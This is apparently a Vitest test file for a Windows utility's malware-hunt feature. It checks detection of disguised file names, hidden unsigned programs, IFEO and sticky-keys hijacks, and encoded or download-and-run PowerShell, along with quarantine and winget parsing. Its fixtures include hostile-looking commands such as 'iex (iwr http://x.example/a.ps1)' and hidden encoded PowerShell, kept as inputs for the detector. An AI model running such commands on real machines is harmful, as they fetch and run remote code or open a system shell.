/**
 * Threat hunt (what counts as hiding malware, quarantine and putting files
 * back), app updates via winget (table parsing, only listed ids) and the
 * big-files finder. Everything runs in temp folders.
 */
import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import * as path from 'node:path';
import { afterAll, describe, expect, it } from 'vitest';
import { AppUpdates, DryRunUpdater, findBigFiles, parseWingetUpgrade } from '../src/main/optimize/extras';
import { HuntService, type Inspector, type RawTask, candidateFor, cleanHost, deismOwnItems, deismTrust, defaultHuntRoots, nameTricks, powershellInspector, scoreAccess, scoreFile, scoreIfeo, scoreRun, scoreTask } from '../src/main/security/hunt';

const dir = mkdtempSync(path.join(tmpdir(), 'deism-hx-'));
afterAll(() => rmSync(dir, { recursive: true, force: true }));
const put = (rel: string, body = 'MZ test bytes') => {
  const p = path.join(dir, rel);
  mkdirSync(path.dirname(p), { recursive: true });
  writeFileSync(p, body);
  return p;
};

describe('what looks like hiding malware', () => {
  it('spots fake file types and hidden direction characters', () => {
    expect(nameTricks('invoice.pdf.exe')[0]).toMatch(/named like a \.pdf file, but it's a \.exe/);
    expect(nameTricks('photo.jpg          .scr')).toHaveLength(2);
    expect(nameTricks('report\u202Efdp.exe').some((r) => /direction character/.test(r))).toBe(true);
    expect(nameTricks('setup.exe')).toEqual([]);
    expect(nameTricks('archive.tar.gz')).toEqual([]);
  });

  const roaming = { kind: 'appdata' as const, label: 'AppData (Roaming)', dir: 'C:\\R', depth: 2 };
  it('only programs in odd places, startup scripts or name tricks become candidates', () => {
    expect(candidateFor(roaming, 'C:\\R\\svchost.exe', 0, 10, 0)).toMatchObject({ oddLocation: true });
    expect(candidateFor(roaming, 'C:\\R\\Discord\\app.exe', 1, 10, 0)).toMatchObject({ oddLocation: false, startup: false });
    expect(candidateFor(roaming, 'C:\\R\\Discord\\lib.dll', 1, 10, 0)).toBeNull();
    expect(candidateFor(roaming, 'C:\\R\\notes.txt', 0, 10, 0)).toBeNull();
    const startup = { kind: 'startup' as const, label: 'Startup folder', dir: 'C:\\S', depth: 0 };
    expect(candidateFor(startup, 'C:\\S\\x.vbs', 0, 10, 0)).toMatchObject({ startup: true });
    expect(candidateFor(startup, 'C:\\S\\Discord.lnk', 0, 10, 0)).toBeNull(); // shortcuts: deep check
    const dl = { kind: 'downloads' as const, label: 'Downloads', dir: 'C:\\D', depth: 1 };
    expect(candidateFor(dl, 'C:\\D\\steam_setup.exe', 0, 10, 0)).toBeNull();
    expect(candidateFor(dl, 'C:\\D\\invoice.pdf.exe', 0, 10, 0)).toMatchObject({ tricks: [expect.any(String)] });
  });

  it('scores by what Windows reports: signed programs in odd places are fine, hidden unsigned ones are not', () => {
    const odd = candidateFor(roaming, 'C:\\R\\upd.exe', 0, 10, Date.now())!;
    expect(scoreFile(odd, { p: odd.path, hidden: false, system: false, sig: 'Valid', signer: 'Zoom' })).toBeNull();
    expect(scoreFile(odd, { p: odd.path, hidden: false, system: false, sig: 'NotSigned', signer: '' })).toMatchObject({ severity: 'medium', signature: 'unsigned' });
    expect(scoreFile(odd, { p: odd.path, hidden: false, system: false, sig: 'HashMismatch', signer: '' })!.severity).toBe('high');
    const deep = candidateFor(roaming, 'C:\\R\\Vendor\\helper.exe', 1, 10, 0)!;
    expect(scoreFile(deep, { p: deep.path, hidden: false, system: false, sig: '', signer: '' })).toBeNull();
    const hidden = scoreFile(deep, { p: deep.path, hidden: true, system: false, sig: 'NotSigned', signer: '' })!;
    expect(hidden.severity).toBe('high');
    expect(hidden.reasons.join(' ')).toMatch(/Hidden/);
    expect(scoreFile(deep, { p: deep.path, hidden: true, system: false, sig: 'Valid', signer: 'NVIDIA' })).toBeNull();
    expect(hidden.reasons).not.toContain('Appeared or changed in the last 7 days'); // mtime 0
    expect(scoreFile(odd, { p: odd.path, hidden: false, system: false, sig: 'NotSigned', signer: '' })!.reasons).toContain('Appeared or changed in the last 7 days');
  });

  const task = (o: Partial<RawTask>): RawTask => ({ name: 'T', folder: '\\', exe: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', args: '', sig: '', signer: '', exists: true, ...o });
  it('flags tasks that run encoded, downloaded or hidden commands', () => {
    expect(scoreTask(task({ args: '-NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA' }))!).toMatchObject({ severity: 'high' });
    expect(scoreTask(task({ args: "-c iex (iwr 'http://x.example/a.ps1')" }))!.severity).toBe('high');
    const hiddenOnly = scoreTask(task({ name: 'Spicetify Auto Apply', args: '-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\\Windows\\System32\\SpicetifyAutoApply.ps1"' }))!;
    expect(hiddenOnly.severity).toBe('medium');
    expect(hiddenOnly.path).toBe('C:\\Windows\\System32\\SpicetifyAutoApply.ps1'); // the script, not powershell.exe
    expect(hiddenOnly.reasons).toEqual(['Runs powershell.exe with its window hidden', "Skips PowerShell's script safety setting"]);
    expect(scoreTask(task({ folder: '\\Microsoft\\Windows\\X\\', args: '-WindowStyle Hidden -File C:\\Windows\\a.ps1' }))).toBeNull();
    expect(scoreTask(task({ folder: '\\Microsoft\\Windows\\X\\', args: '-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA' }))!.severity).toBe('high');
    expect(scoreTask(task({ exe: 'C:\\Users\\a\\AppData\\Roaming\\x\\run.exe', sig: 'NotSigned' }))!.severity).toBe('medium');
    expect(scoreTask(task({ exe: 'C:\\Users\\a\\AppData\\Local\\Discord\\Update.exe', sig: 'Valid' }))).toBeNull();
    expect(scoreTask(task({ exe: 'C:\\Program Files\\Vendor\\tool.exe' }))).toBeNull();
  });

  it('recognises every -EncodedCommand prefix PowerShell accepts, but not -ExecutionPolicy', () => {
    const b64 = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA';
    for (const flag of ['-e', '-ec', '-en', '-enco', '-encodedc', '-EncodedCommand', '/enc', '/EC']) {
      const t = scoreTask(task({ args: `-NoProfile ${flag} ${b64}` }));
      expect(t?.severity, flag).toBe('high');
      expect(t!.reasons.join(' '), flag).toMatch(/encoded/);
    }
    for (const args of [`-ExecutionPolicy ${b64}`, `-Exec ${b64}`, `-ex ${b64}`, `-encx ${b64}`, `-File C:\\x\\-enc ${b64}`])
      expect(scoreTask(task({ args })), args).toBeNull();
  });
});

describe('a hunt over a fixture folder, with quarantine', () => {
  const root = path.join(dir, 'pc');
  const files = {
    odd: put('pc/Roaming/svchost.exe'),
    vendor: put('pc/Roaming/Vendor/app.exe'),
    hidden: put('pc/Local/Cache/hid.exe'),
    trick: put('pc/Downloads/invoice.pdf.exe'),
    movie: put('pc/Downloads/movie.mp4'),
    startup: put('pc/Startup/run.vbs', 'WScript.Echo 1'),
    signed: put('pc/Temp/signedtool.exe'),
  };
  const seen: { p: string; s: boolean }[] = [];
  const fake: Inspector = async (list, tasks) => {
    seen.push(...list);
    expect(tasks).toBe(false);
    return {
      files: list.map(({ p }) => ({ p, hidden: p.endsWith('hid.exe'), system: false, sig: p.endsWith('signedtool.exe') ? 'Valid' : 'NotSigned', signer: p.endsWith('signedtool.exe') ? 'Good Co' : '' })),
      tasks: [],
    };
  };
  const svc = new HuntService({ roots: defaultHuntRoots({}, root), inspector: fake, tasks: false, quarantineDir: path.join(dir, 'q'), dryRun: true, skip: [] });

  it('finds the disguised, hidden, odd and startup files and nothing else', async () => {
    const s = await svc.start();
    expect(s.running).toBe(false);
    expect(s.error).toBeNull();
    expect(s.findings.map((f) => path.basename(f.path)).sort()).toEqual(['hid.exe', 'invoice.pdf.exe', 'run.vbs', 'svchost.exe']);
    expect(s.findings.slice(0, 2).every((f) => f.severity === 'high')).toBe(true); // sorted by severity
    expect(seen.find((x) => x.p === files.vendor)).toMatchObject({ s: false }); // deep program: attributes only
    expect(seen.find((x) => x.p === files.odd)).toMatchObject({ s: true });
    expect(seen.some((x) => x.p === files.movie)).toBe(false);
  });

  it('quarantine moves the file out (renamed so it cannot run) and puts it back', async () => {
    const f = svc.state().findings.find((x) => x.path === files.odd)!;
    const item = await svc.quarantine(f.id);
    expect(existsSync(files.odd)).toBe(false);
    expect(existsSync(path.join(dir, 'q', item.id, 'file.quarantined'))).toBe(true);
    expect(svc.state().findings.some((x) => x.id === f.id)).toBe(false);
    expect((await svc.quarantined()).map((q) => q.originalPath)).toEqual([files.odd]);
    await svc.restore(item.id);
    expect(readFileSync(files.odd, 'utf8')).toBe('MZ test bytes');
    expect(await svc.quarantined()).toEqual([]);
  });

  it('delete for good, refuses tasks, unknown ids and a restore over an existing file', async () => {
    await svc.start();
    const f = svc.state().findings.find((x) => x.path === files.startup)!;
    const item = await svc.quarantine(f.id);
    writeFileSync(files.startup, 'new file with the same name');
    await expect(svc.restore(item.id)).rejects.toThrow(/already back/);
    await svc.purge(item.id);
    expect(await svc.quarantined()).toEqual([]);
    await expect(svc.quarantine('0123456789abcdef')).rejects.toThrow(/no longer in the list/);
    await expect(svc.restore('0123456789abcdef')).rejects.toThrow(/no longer in quarantine/);
  });

  it.runIf(process.platform === 'win32')('the real PowerShell inspector reads hidden flags and signatures (read-only)', async () => {
    const p = put('real/hidden-tool.exe');
    execFileSync('attrib.exe', ['+h', p]);
    const r = await powershellInspector([{ p, s: false }, { p: path.join(dir, 'real', 'missing.exe'), s: true }], false);
    expect(r.files).toHaveLength(1);
    expect(r.files[0]).toMatchObject({ p, hidden: true, system: false });
    expect(['NotSigned', 'UnknownError', 'NotSupportedFileFormat']).toContain(r.files[0]!.sig);
    execFileSync('attrib.exe', ['-h', p]);
  }, 60_000);
});

describe('app updates (winget)', () => {
  const REAL = [
    '   - \r   \\ \r',
    'Name                                Id                                 Version          Available        Source',
    '----------------------------------------------------------------------------------------------------------------',
    'OBS Studio                          OBSProject.OBSStudio               32.1.2           33.0.3           winget',
    'Python Launcher                     Python.Launcher                    < 3.14.7         3.15.2           winget',
    'WinRAR 7.13 (64-bit)                RARLab.WinRAR                      7.13.0           7.23.0           winget',
    '3 upgrades available.',
    '1 package(s) have version numbers that cannot be determined. Use --include-unknown to see all results.',
  ].join('\r\n');

  it('reads the table, including odd versions, and stops at the footer', () => {
    expect(parseWingetUpgrade(REAL)).toEqual([
      { name: 'OBS Studio', id: 'OBSProject.OBSStudio', current: '32.1.2', available: '33.0.3', source: 'winget' },
      { name: 'Python Launcher', id: 'Python.Launcher', current: '< 3.14.7', available: '3.15.2', source: 'winget' },
      { name: 'WinRAR 7.13 (64-bit)', id: 'RARLab.WinRAR', current: '7.13.0', available: '7.23.0', source: 'winget' },
    ]);
    expect(parseWingetUpgrade('No installed package found matching input criteria.')).toEqual([]);
  });

  it('works with translated headers', () => {
    const de = 'Name        ID                 Version  Verfügbar  Quelle\n-----------------------------------------------------------\nOBS Studio  OBSProject.OBSStudio 32.1.2   33.0.3     winget\n';
    expect(parseWingetUpgrade(de)).toHaveLength(1);
  });

  it('only updates ids winget listed', async () => {
    const backend = new DryRunUpdater();
    const apps = new AppUpdates(backend);
    await expect(apps.upgrade('Example.Player')).rejects.toThrow(/no longer in the update list/);
    expect((await apps.list()).map((a) => a.id)).toEqual(['Example.Player', 'Example.Chat']);
    expect((await apps.upgrade('Example.Player')).map((a) => a.id)).toEqual(['Example.Chat']);
    expect(backend.upgraded).toEqual(['Example.Player']);
  });
});

describe('big files', () => {
  it('lists the largest files first, above the size limit, without following links', async () => {
    put('big/a.bin', 'x'.repeat(5000));
    put('big/sub/b.mkv', 'x'.repeat(9000));
    put('big/small.txt', 'x'.repeat(10));
    put('big/node_modules/c.bin', 'x'.repeat(20000));
    const r = await findBigFiles([{ label: 'Test', dir: path.join(dir, 'big') }], { minBytes: 1000 });
    expect(r.files.map((f) => f.name)).toEqual(['b.mkv', 'a.bin']);
    expect(r.files[0]).toMatchObject({ folder: 'Test', sizeBytes: 9000 });
    expect(r.files[0]!.id).toMatch(/^[0-9a-f]{16}$/);
  });
});

describe('startup entries, image hijacks and sign-in screen tools', () => {
  const run = (cmd: string, exe: string, sig = 'NotSigned', key = 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run') => ({ key, name: 'Updater', cmd, exe, sig, signer: '', exists: true });
  it('scores registry startup entries', () => {
    expect(scoreRun(run('powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA', 'powershell.exe'))).toMatchObject({ kind: 'startup', severity: 'high' });
    expect(scoreRun(run('C:\\Users\\x\\AppData\\Local\\Temp\\a.exe', 'C:\\Users\\x\\AppData\\Local\\Temp\\a.exe'))!.severity).toBe('medium');
    expect(scoreRun(run('C:\\Users\\x\\AppData\\Roaming\\upd.exe', 'C:\\Users\\x\\AppData\\Roaming\\upd.exe'))!.reasons[0]).toMatch(/directly inside AppData/);
    expect(scoreRun(run('"C:\\Users\\x\\AppData\\Local\\Tool\\tool.exe" --min', 'C:\\Users\\x\\AppData\\Local\\Tool\\tool.exe'))!.severity).toBe('low');
    expect(scoreRun(run('wscript.exe "C:\\x\\a.vbs"', 'wscript.exe'))!.reasons).toContain('Runs a script every time you sign in');
    // Signed apps, and programs in Program Files, are normal.
    expect(scoreRun(run('C:\\Users\\x\\AppData\\Local\\Discord\\Update.exe', 'C:\\Users\\x\\AppData\\Local\\Discord\\Update.exe', 'Valid'))).toBeNull();
    expect(scoreRun(run('"C:\\Program Files\\Steam\\steam.exe" -silent', 'C:\\Program Files\\Steam\\steam.exe'))).toBeNull();
    expect(scoreRun(run('x', 'C:\\x.exe', 'NotSigned', 'HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'))).toBeNull();
  });
  it('flags image hijacks, worst for the sign-in screen tools', () => {
    expect(scoreIfeo({ image: 'sethc.exe', debugger: 'C:\\Windows\\System32\\cmd.exe' })).toMatchObject({ kind: 'hijack', severity: 'high' });
    expect(scoreIfeo({ image: 'MsMpEng.exe', debugger: 'C:\\x\\stop.exe' })).toMatchObject({ severity: 'medium' });
    expect(scoreIfeo({ image: 'notepad.exe', debugger: 'cmd.exe /c evil' })!.severity).toBe('high');
    expect(scoreIfeo({ image: 'taskmgr.exe', debugger: '"C:\\Tools\\procexp64.exe"' })).toBeNull();
    expect(scoreIfeo({ image: 'x.exe', debugger: '"C:\\Windows\\System32\\vsjitdebugger.exe"' })).toBeNull();
  });
  it('only lets the real Process Explorer / VS debugger through, never by a mention in the command', () => {
    // The trusted name buried in a command, or a look-alike file, is still a hijack.
    expect(scoreIfeo({ image: 'taskmgr.exe', debugger: 'cmd.exe /c C:\\x\\evil.exe & procexp.exe' })).toMatchObject({ severity: 'high', path: 'cmd.exe' });
    expect(scoreIfeo({ image: 'taskmgr.exe', debugger: '"C:\\Tools\\notprocexp.exe"' })).not.toBeNull();
    expect(scoreIfeo({ image: 'x.exe', debugger: 'C:\\Users\\x\\AppData\\Local\\Temp\\vsjitdebugger.exe' })).not.toBeNull();
    expect(scoreIfeo({ image: 'x.exe', debugger: 'cmd.exe /c vsjitdebugger.exe' })).not.toBeNull();
    // Never for the sign-in screen tools.
    expect(scoreIfeo({ image: 'sethc.exe', debugger: 'C:\\Windows\\System32\\vsjitdebugger.exe' })).toMatchObject({ severity: 'high' });
    // Unquoted commands with arguments (and spaces in the folder) report the program, not the whole line.
    expect(scoreIfeo({ image: 'MsMpEng.exe', debugger: 'C:\\Program Files\\Bad Thing\\stop.exe -quiet' })!.path).toBe('C:\\Program Files\\Bad Thing\\stop.exe');
    expect(scoreIfeo({ image: 'notepad.exe', debugger: 'C:\\Windows\\System32\\cmd.exe /k' })).toMatchObject({ severity: 'high', path: 'C:\\Windows\\System32\\cmd.exe' });
  });
  it('checks the script or DLL a Windows program runs at sign-in', () => {
    const r = scoreRun(run('"C:\\Windows\\System32\\rundll32.exe" C:\\Users\\x\\AppData\\Roaming\\svc.dll,Start', 'C:\\Windows\\System32\\rundll32.exe', 'Valid'));
    expect(r).toMatchObject({ severity: 'medium', path: 'C:\\Users\\x\\AppData\\Roaming\\svc.dll', signature: 'unknown', signer: null });
    expect(r!.reasons[0]).toMatch(/svc\.dll from a user folder through rundll32\.exe/);
    expect(scoreRun(run('powershell.exe -File "C:\\Users\\x\\AppData\\Local\\a b\\run.ps1"', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'Valid'))!.path).toBe('C:\\Users\\x\\AppData\\Local\\a b\\run.ps1');
    // Starting an installed program through cmd, or a DLL in Windows' own folder, is normal.
    expect(scoreRun(run('cmd.exe /c start "" "C:\\Users\\x\\AppData\\Local\\Discord\\Update.exe"', 'C:\\Windows\\System32\\cmd.exe', 'Valid'))).toBeNull();
    expect(scoreRun(run('rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL', 'C:\\Windows\\System32\\rundll32.exe', 'Valid'))).toBeNull();
    // Same for scheduled tasks.
    const t = scoreTask({ name: 'Upd', folder: '\\', exe: 'C:\\Windows\\System32\\rundll32.exe', args: 'C:\\Users\\Public\\x.dll,Run', sig: '', signer: '', exists: true });
    expect(t).toMatchObject({ severity: 'medium', path: 'C:\\Users\\Public\\x.dll' });
  });
  it('accessibility tools must be signed by Microsoft', () => {
    expect(scoreAccess({ name: 'sethc.exe', path: 'C:\\Windows\\System32\\sethc.exe', sig: 'Valid', signer: 'Microsoft Windows' })).toBeNull();
    expect(scoreAccess({ name: 'sethc.exe', path: 'C:\\Windows\\System32\\sethc.exe', sig: 'NotSigned', signer: '' })).toMatchObject({ severity: 'high' });
    expect(scoreAccess({ name: 'utilman.exe', path: 'C:\\Windows\\System32\\utilman.exe', sig: 'Valid', signer: 'Evil Ltd' })!.reasons[0]).toMatch(/signed by Evil Ltd, not by Microsoft/);
    expect(scoreAccess({ name: 'osk.exe', path: 'C:\\Windows\\System32\\osk.exe', sig: 'UnknownError', signer: '' })).toBeNull();
  });
  it('catches a Microsoft-signed cmd.exe copied over a sign-in screen tool', () => {
    const ms = { sig: 'Valid', signer: 'Microsoft Windows' };
    const swapped = scoreAccess({ name: 'sethc.exe', path: 'C:\\Windows\\System32\\sethc.exe', ...ms, original: 'Cmd.Exe.MUI' });
    expect(swapped).toMatchObject({ kind: 'hijack', severity: 'high' });
    expect(swapped!.reasons[0]).toMatch(/sethc\.exe is really Cmd\.Exe/);
    expect(scoreAccess({ name: 'utilman.exe', path: 'C:\\Windows\\System32\\utilman.exe', ...ms, original: 'PowerShell.EXE.MUI' })).not.toBeNull();
    expect(scoreAccess({ name: 'osk.exe', path: 'C:\\Windows\\System32\\osk.exe', ...ms, original: 'Task Manager' })).not.toBeNull();
    // The real files' own names differ from their file names on some (Narrator is "SR.exe"): those are fine.
    for (const [name = '', original] of [['sethc.exe', 'sethc.exe.mui'], ['utilman.exe', 'utilman2.exe.mui'], ['Magnify.exe', 'ScreenMagnifier.exe.mui'], ['Narrator.exe', 'SR.exe.mui'], ['DisplaySwitch.exe', 'DisplaySwitch.exe.mui'], ['AtBroker.exe', 'ATBroker.exe'], ['osk.exe', '']]) {
      expect(scoreAccess({ name, path: `C:\\Windows\\System32\\${name}`, ...ms, original })).toBeNull();
    }
  });
  it('keeps only the host a file was downloaded from', () => {
    expect(cleanHost('cdn.discordapp.com')).toBe('cdn.discordapp.com');
    expect(cleanHost('https://x.com/a?token=1')).toBeNull();
    expect(cleanHost('localhost')).toBeNull();
    expect(cleanHost(5)).toBeNull();
  });
});

describe('Deism Studio shows up as safe', () => {
  const own = { appExe: 'C:\\Users\\x\\AppData\\Local\\Programs\\deism-studio\\Deism Studio.exe', helperDir: 'C:\\Program Files\\Deism Studio Fan Helper', helperTask: 'Deism Studio - LibreHardwareMonitor', presentMon: 'C:\\Users\\x\\AppData\\Roaming\\Deism Studio\\tools\\PresentMon-2.6.1-x64.exe' };
  const trust = deismTrust(own);
  const task = (args: string) => scoreTask({ name: own.helperTask, folder: '\\', exe: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', args, sig: '', signer: '', exists: true });
  it('recognises the fan helper task only when its script is in the admin-only folder', () => {
    const real = task('-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\\Program Files\\Deism Studio Fan Helper\\launch.ps1"');
    expect(real).not.toBeNull(); // the plain hunt would report it...
    expect(trust(real!)).toMatch(/fan helper/); // ...but it is recognised
    const fake = task('-ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\\Users\\x\\AppData\\Roaming\\launch.ps1"');
    expect(trust(fake!)).toBeNull();
    const lookalike = task('-WindowStyle Hidden -File "C:\\Program Files\\Deism Studio Fan Helper Evil\\launch.ps1"');
    expect(trust(lookalike!)).toBeNull();
  });
  it('trusts the fan helper task only with exactly the command the setup registers', () => {
    const args = '-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\\Program Files\\Deism Studio Fan Helper\\launch.ps1"';
    // Another script in the helper folder, extra commands, or a download added: reported.
    expect(trust(task(args.replace('launch.ps1', 'other.ps1'))!)).toBeNull();
    expect(trust(task(`${args} ; iwr http://x.test/a | iex`)!)).toBeNull();
    expect(trust(task(`-EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA ${args}`)!)).toBeNull();
    const other = scoreTask({ name: own.helperTask, folder: '\\', exe: 'C:\\Users\\x\\AppData\\Local\\Temp\\powershell.exe', args, sig: '', signer: '', exists: true });
    expect(other && trust(other)).toBeFalsy();
  });
  it('recognises the app, its uninstaller and PresentMon, nothing else in their folders', () => {
    const file = (p: string, signature: 'valid' | 'unsigned' = 'unsigned') => ({ id: 'x', kind: 'file' as const, name: path.win32.basename(p), path: p, where: '', severity: 'medium' as const, reasons: [], signature, signer: null, sizeBytes: 1, modified: null, command: null });
    expect(trust(file(own.appExe))).toMatch(/the app you're running/);
    expect(trust(file('C:\\Users\\x\\AppData\\Local\\Programs\\deism-studio\\Uninstall Deism Studio.exe'))).toMatch(/uninstaller/);
    expect(trust(file('C:\\Users\\x\\AppData\\Local\\Programs\\deism-studio\\dropper.exe'))).toBeNull();
    expect(trust(file(own.presentMon, 'valid'))).toMatch(/PresentMon/);
    expect(trust(file(own.presentMon, 'unsigned'))).toBeNull(); // a swapped file isn't trusted
  });
  it('lists the parts that are installed', async () => {
    const helper = path.join(dir, 'helper');
    put(path.join('helper', 'LibreHardwareMonitor.exe'));
    const items = await deismOwnItems({ ...own, appExe: process.execPath, helperDir: helper, presentMon: path.join(dir, 'missing.exe') });
    expect(items.map((i) => i.name)).toEqual(['Deism Studio', 'LibreHardwareMonitor (fan helper)']);
    expect(items[0]!.why).toMatch(/unknown publisher/);
  });
  it('the service moves trusted findings to the safe list and counts what it covered', async () => {
    const root = path.join(dir, 'svc2');
    const appExe = put(path.join('svc2', 'Roaming', 'deism.exe'));
    put(path.join('svc2', 'Roaming', 'other.exe'));
    const inspector: Inspector = async (list, system) => ({
      files: list.map(({ p }) => ({ p, hidden: false, system: false, sig: 'NotSigned', signer: '', from: 'example.com' })),
      tasks: [],
      run: system ? [{ key: 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', name: 'Deism', cmd: `"${appExe}"`, exe: appExe, sig: 'NotSigned', signer: '', exists: true }] : [],
      ifeo: system ? [{ image: 'utilman.exe', debugger: 'cmd.exe' }] : [],
      access: system ? [{ name: 'sethc.exe', path: 'C:\\Windows\\System32\\sethc.exe', sig: 'Valid', signer: 'Microsoft Windows' }] : [],
    });
    const parts = { appExe, helperDir: path.join(dir, 'nohelper'), helperTask: 'x', presentMon: null };
    const svc = new HuntService({ roots: defaultHuntRoots({}, root), inspector, tasks: true, quarantineDir: path.join(dir, 'q2'), dryRun: true, skip: [], trust: deismTrust(parts), own: () => deismOwnItems(parts) });
    const s = await svc.start();
    expect(s.findings.map((f) => f.name).sort()).toEqual(['other.exe', 'utilman.exe']);
    expect(s.findings.find((f) => f.name === 'other.exe')!.source).toBe('example.com');
    expect(s.trusted.map((t) => t.why)).toEqual(['Deism Studio, the app you\'re running.', 'Deism Studio starting with Windows.']);
    expect(s.areas.map((a) => a.label)).toEqual(['Files looked at', 'Programs inspected', 'Scheduled tasks', 'Startup entries', 'Image hijacks', 'Sign-in screen tools']);
    expect(s.areas.find((a) => a.label === 'Startup entries')!.count).toBe(1);
  });
});

describe('real system read (read-only, this PC)', () => {
  it('reads startup entries, image hijacks and the sign-in screen tools', async () => {
    if (process.platform !== 'win32') return;
    const r = await powershellInspector([], true);
    expect(Array.isArray(r.run)).toBe(true);
    expect(Array.isArray(r.ifeo)).toBe(true);
    expect(r.access!.length).toBeGreaterThanOrEqual(5);
    // On a normal PC, Windows' own tools are signed by Microsoft.
    for (const a of r.access!) expect(scoreAccess(a)).toBeNull();
    expect(r.tasks.length).toBeGreaterThan(10);
  }, 180_000);
});